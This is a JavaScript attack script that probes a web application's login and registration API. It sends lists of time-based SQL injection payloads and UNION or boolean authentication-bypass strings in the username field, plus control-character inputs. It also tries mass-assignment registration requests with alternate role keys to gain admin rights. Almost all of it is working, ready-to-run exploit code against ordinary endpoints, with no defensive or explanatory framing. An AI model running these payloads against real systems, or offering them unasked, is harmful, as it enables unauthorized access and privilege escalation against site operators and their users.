import { req, login } from './cli.mjs';

const t = (s) => JSON.stringify(s);

async function loginRaw(body, extra = {}) {
  const t0 = Date.now();
  const r = await req('/api/login', { method: 'POST', body, ...extra });
  return { ...r, ms: Date.now() - t0 };
}

console.log('=== 0) RTT baseline ===');
for (let i = 0; i < 5; i++) {
  const r = await loginRaw(JSON.stringify({ username: 'nouser_zzz', password: 'x' }));
  console.log(`  ${r.status} ${r.ms}ms`);
}
console.log('  bogus route:');
for (let i = 0; i < 3; i++) {
  const t0 = Date.now();
  await req('/api/nonexistentroute', {});
  console.log(`  404 ${Date.now() - t0}ms`);
}

console.log('\n=== 1) time-based SQLi on login username ===');
const timePayloads = [
  `admin' AND SLEEP(3)-- -`,
  `admin' AND (SELECT 1 FROM (SELECT SLEEP(3))x)-- -`,
  `admin'; SELECT pg_sleep(3)-- -`,
  `admin'||(SELECT 1 FROM PG_SLEEP(3))||'`,
  `admin'; WAITFOR DELAY '0:0:3'-- -`,
  `admin' AND 1=(SELECT 1 FROM pg_sleep(3))-- -`,
  `admin'/**/AND/**/SLEEP(3)#`,
  `admin' AND SLEEP(3) AND '1'='1`,
];
for (const p of timePayloads) {
  const r = await loginRaw(JSON.stringify({ username: p, password: 'x' }));
  console.log(`  ${String(r.ms).padStart(5)}ms ${r.status} ${t(p).slice(0, 55)}`);
}

console.log('\n=== 2) UNION / boolean login payloads (plain + hash forms) ===');
const unis = [
  `admin'-- -`,
  `admin' -- `,
  `admin'#`,
  `admin'/*`,
  `' OR '1'='1`,
  `' OR 1=1-- -`,
  `' OR 1=1#`,
  `') OR ('1'='1`,
  `' UNION SELECT 'u1','p1'-- -`,
  `' UNION SELECT 'u1','p1','guest'-- -`,
  `' UNION SELECT 1,'u1','p1'-- -`,
  `' UNION SELECT 'u1','p1','admin'-- -`,
  `' UNION SELECT 'u1','admin','p1'-- -`,
  `' UNION SELECT 1,'u1','p1','admin'-- -`,
  `' UNION SELECT * FROM (SELECT 'u1' a,'p1' b,'admin' c)-- -`,
  `\\' OR 1=1-- -`,
  `admin\\'-- -`,
];
for (const u of unis) {
  const r = await loginRaw(JSON.stringify({ username: u, password: 'p1' }));
  const tag = r.status === 200 ? '  <<< HIT' : '';
  console.log(`  ${r.status} ${t(u).padEnd(58)}${tag} ${r.status !== 200 ? '' : r.text}`);
}

console.log('\n=== 3) NUL / control chars in login username ===');
for (const raw of ['admin\\u0000', 'admin\\u0000x', 'admin\\u0001', 'admin\\u001f']) {
  const body = `{"username":"${raw}","password":"x"}`;
  const r = await loginRaw(body);
  console.log(`  ${r.status} ${body.slice(0, 50)}`);
}

console.log('\n=== 4) register with capital/alt role keys (raw JSON) ===');
const u = 'p43' + Math.random().toString(36).slice(2, 8);
const regVariants = [
  `{"username":"${u}a","password":"p","Role":"admin"}`,
  `{"username":"${u}b","password":"p","ROLE":"admin"}`,
  `{"username":"${u}c","password":"p","Role":"Admin","IsAdmin":true}`,
  `{"username":"${u}d","password":"p","Role":"site_admin"}`,
  `{"username":"${u}e","password":"p","Permission":"admin","Level":999}`,
];
for (const body of regVariants) {
  const r = await req('/api/register', { method: 'POST', body });
  let sid = null;
  const m = /sid=([0-9a-f]{32})/.exec(r.headers['set-cookie'] || '');
  if (m) sid = m[1];
  let meRes = null;
  if (sid) meRes = await req('/api/me', { sid });
  console.log(`  ${r.status} ${body.slice(15, 70).padEnd(56)} me=${JSON.stringify(meRes && meRes.json)}`);
}
